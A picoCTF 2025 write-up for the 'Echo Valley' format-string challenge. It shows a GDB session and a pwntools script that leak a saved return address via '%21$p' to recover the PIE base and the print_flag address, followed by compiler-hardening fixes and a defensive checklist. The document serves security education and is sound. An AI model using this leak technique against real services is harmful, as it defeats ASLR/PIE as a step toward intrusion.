---
title: "picoCTF 2025 — Echo Valley: PIE Base Calculations & Format Hardening"
description: "Calculating ELF symbol offsets under PIE and enforcing constant format strings — practical walkthrough, root-cause analysis, and defensive engineering checklist."
pubDate: "2025-06-25"
slug: "picoctf-2025-echo-valley-format-string-pie-audit"
category: "Pwn"
series: "picoctf"
seriesOrder: 52
difficulty: "Intermediate"
tags: ["picoctf", "pwn", "format-string", "mitigations"]
officialUrl: "https://play.picoctf.org/"
featured: false
comments: true
readingTime: 4
---

Halloo, **SuiiKawaii** here! 👋✨ **Echo Valley** from picoCTF 2025 is a textbook reminder of how a single unformatted `printf(buf)` call can undermine ASLR/PIE even when every modern ELF mitigation is turned on. In this write-up, we inspect the binary's protections, verify how PIE base calculations work from a leaked stack pointer, and lock down the C source with compiler-enforced format hardening.

![Suisei Intro](/assets/images/picoctf/suisei-8.gif)

---

## Binary Mitigations & The Format String Flaw

When an ELF binary passes user-controlled input directly as the first argument to `printf(input)` instead of `printf("%s", input)`, the formatter treats any `%` sequences in `input` as instructions to read registers and stack slots (`%p`, `%x`, `%s`) or write byte counts to memory (`%n`, `%hn`).

With **Position Independent Executable (PIE)** enabled, the kernel loads the binary's `.text` segment at a randomized base address on every execution. However, **relative offsets between functions and instructions inside the ELF remain constant**—meaning a single leaked code pointer from the stack immediately discloses the randomized PIE base.

---

## Inspecting Protections & Static Offsets

Before debugging, verify which mitigations are active and inspect the static symbol offsets of the echo loop and any privileged target functions (such as `print_flag`):

```bash
# Check ELF mitigations and inspect static function addresses
checksec --file=./valley
# [*] './valley'
#     Arch:     amd64-64-little
#     RELRO:    Full RELRO
#     Stack:    Canary found
#     NX:       NX enabled
#     PIE:      PIE enabled

nm -n ./valley | grep -E "main|echo_valley|print_flag"
# 0000000000001269 T print_flag
# 0000000000001300 T echo_valley
# 000000000000140a T main

objdump -d -M intel ./valley | grep -A 8 "<main>:"
```

Notice **Full RELRO** is enabled: the Global Offset Table (`.got.plt`) is mapped read-only after dynamic linking, so traditional GOT overwrites fail cleanly—forcing any stack corruption analysis to examine saved return addresses or stack frame pointers instead.

---

## PIE Base Calculation & Stack Frame Verification

In x86-64 System V ABI, `printf` consumes its first 5 varargs from registers (`RSI`, `RDX`, `RCX`, `R8`, `R9`) before walking `$RSP` upwards starting at positional parameter `%6$p`. By testing positional leaks locally in GDB, you can identify which stack slot holds the saved return address back into `main`:

```text
pwndbg> b *echo_valley+0x8e   # Break right at call printf@plt
pwndbg> r <<< "%20\$p.%21\$p"
pwndbg> x/22gx $rsp
0x7fffffffe180: 0x252e702430322500  0x0000000000702431
...
0x7fffffffe218: 0x000055555555541f  <- Saved RIP inside main+0x15
pwndbg> vmmap valley
    0x555555554000     0x555555555000 r--p     1000      0 /lab/valley
```

Subtracting the static return offset (`0x141f`, confirmed via `objdump -d`) from the leaked runtime pointer `0x55555555541f` recovers the exact PIE base `0x555555554000`. Here is a clean local verification script that checks PIE base alignment (`base & 0xfff == 0`) across runs:

```python
from pwn import context, ELF, process

context.binary = elf = ELF("./valley", checksec=False)

def verify_pie_leak(slot: int, return_insn_offset: int) -> None:
    io = process(elf.path)
    io.recvuntil(b"Shouting:")
    io.sendline(f"%{slot}$p".encode())
    line = io.recvline_contains(b"0x")
    leaked_rip = int(line.strip().split()[-1], 16)

    pie_base = leaked_rip - return_insn_offset
    assert pie_base & 0xfff == 0, f"Misaligned PIE base: {hex(pie_base)}"

    elf.address = pie_base
    print(f"Leaked RIP : {hex(leaked_rip)}")
    print(f"PIE Base   : {hex(elf.address)}")
    print(f"print_flag : {hex(elf.symbols['print_flag'])}")
    io.close()

verify_pie_leak(slot=21, return_insn_offset=0x141F)
```

Page alignment (`pie_base & 0xfff == 0`) is an essential sanity check: because ELF segments are mapped on 4 KiB page boundaries, a valid PIE base always ends in `000`.

---

## Enforcing Constant Format Strings & Compiler Hardening

Format string vulnerabilities exist solely because a developer treated data as a format template. Fixing the root cause takes one line, and modern compiler flags guarantee the build fails if anyone reintroduces the pattern:

```c
/* Vulnerable: user-controlled buffer interpreted as format string */
// printf(buf);

/* Hardened: constant format literal, or bypass printf entirely */
printf("%s", buf);
/* Better yet when no formatting is needed: */
fputs(buf, stdout);
```

Compile every C/C++ service with strict format diagnostics and `_FORTIFY_SOURCE=3` (which additionally blocks `%n` writes from non-read-only format strings at runtime in glibc):

```bash
gcc -O2 -Wall -Wextra -Werror=format-security -Wformat=2 \
    -fstack-protector-strong -D_FORTIFY_SOURCE=3 \
    -fPIE -pie -Wl,-z,relro,-z,now -o valley_hardened valley.c
```

---

## Defensive Checklist

- **Promote format warnings to build errors:** Always pass `-Wformat=2 -Werror=format-security` in CI.
- **Avoid `printf` for raw strings:** Use `fputs()` or `fwrite()` whenever formatting isn't required.
- **Keep Full RELRO + Fortify enabled:** `_FORTIFY_SOURCE=3` catches writable format strings containing `%n` even if a bug slips past static review.

Until next time — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/suisei/chibi.gif)
